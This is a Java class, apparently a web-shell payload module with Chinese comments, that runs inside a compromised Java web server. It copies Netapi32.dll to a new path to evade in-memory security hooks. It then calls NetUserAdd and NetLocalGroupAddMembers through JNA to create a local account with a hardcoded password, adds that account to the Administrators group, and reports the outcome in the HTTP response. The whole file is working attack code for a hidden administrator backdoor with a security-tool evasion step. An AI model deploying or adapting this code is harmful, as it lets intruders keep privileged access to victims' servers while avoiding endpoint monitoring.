import com.sun.jna.Function;
import com.sun.jna.Memory;
import com.sun.jna.NativeLibrary;

/**
 * AddUserJNA v4（卸钩版）：java.exe 进程内建号。
 * 1. 从 System32 拷贝全新 Netapi32.dll 副本（绕开内存中的 inline hook）
 * 2. NativeLibrary 加载副本，Function.invokeInt 调 NetUserAdd + NetLocalGroupAddMembers
 * 零子进程、零嵌套类。手工 x64 USER_INFO_1 布局（56 字节）。
 */
public class AddUserJNA5 extends ClassLoader implements Runnable {
    public Object Request;
    public Object Response;
    public Object Session;

    public boolean equals(Object obj) {
        try {
            fillContext(obj);
            String user = "t_ks_jsp";
            String pass = "Test1234!";
            StringBuilder out = new StringBuilder();

            java.nio.file.Files.copy(java.nio.file.Paths.get("C:\\Windows\\System32\\Netapi32.dll"),
                    java.nio.file.Paths.get("C:\\t9s\\Netapi32_c.dll"),
                    java.nio.file.StandardCopyOption.REPLACE_EXISTING);
            NativeLibrary lib = NativeLibrary.getInstance("C:\\t9s\\Netapi32_c.dll");
            Function addUser = lib.getFunction("NetUserAdd");
            Function addMember = lib.getFunction("NetLocalGroupAddMembers");
            Memory grpName = wstr("Administrators");

            Memory namePtr = wstr(user);
            Memory passPtr = wstr(pass);
            Memory u1 = new Memory(56);
            u1.setPointer(0, namePtr);
            u1.setPointer(8, passPtr);
            u1.setInt(16, 0);
            u1.setInt(20, 1);
            u1.setLong(24, 0);
            u1.setLong(32, 0);
            u1.setInt(40, 0x10001);
            u1.setLong(48, 0);

            Number r1 = addUser.invokeInt(new Object[]{null, Integer.valueOf(1), u1, null});
            out.append("NetUserAdd rc=").append(r1)
               .append(r1.intValue() == 0 ? " (USER-CREATED)" : (r1.intValue() == 2224 ? " (USER-EXISTS)" : " (ERR)"));

            String host = java.net.InetAddress.getLocalHost().getHostName();
            Memory member = wstr(host + (char) 92 + user);
            Memory m3 = new Memory(8);
            m3.setPointer(0, member);
            Number r2 = addMember.invokeInt(new Object[]{null, grpName, Integer.valueOf(3), m3, Integer.valueOf(1)});
            out.append("; NetLocalGroupAddMembers rc=").append(r2)
               .append(r2.intValue() == 0 ? " (GROUP-ADDED)" : (r2.intValue() == 2220 ? " (ALREADY-MEMBER)" : " (ERR)"));

            Object so = Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(Response, new Object[0]);
            so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{out.toString().getBytes("UTF-8")});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
        } catch (Exception e) {
            try {
                Object resp = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
                Object w = resp.getClass().getMethod("getWriter", new Class[0]).invoke(resp, new Object[0]);
                w.getClass().getMethod("println", new Class[]{String.class}).invoke(w, new Object[]{"JNA_ERR:" + e.toString()});
            } catch (Exception e2) {
            }
        }
        return true;
    }

    private Memory wstr(String s) {
        byte[] b = new byte[(s.length() + 1) * 2];
        for (int i = 0; i < s.length(); ++i) {
            char c = s.charAt(i);
            b[i * 2] = (byte) c;
            b[i * 2 + 1] = (byte) (c >> 8);
        }
        Memory m = new Memory(b.length);
        m.write(0, b, 0, b.length);
        return m;
    }

    private void fillContext(Object obj) throws Exception {
        String cn = obj.getClass().getName();
        if (cn.indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            java.util.Map m = (java.util.Map) obj;
            this.Session = m.get("session");
            this.Response = m.get("response");
            this.Request = m.get("request");
        }
    }

    public void run() {
    }
}
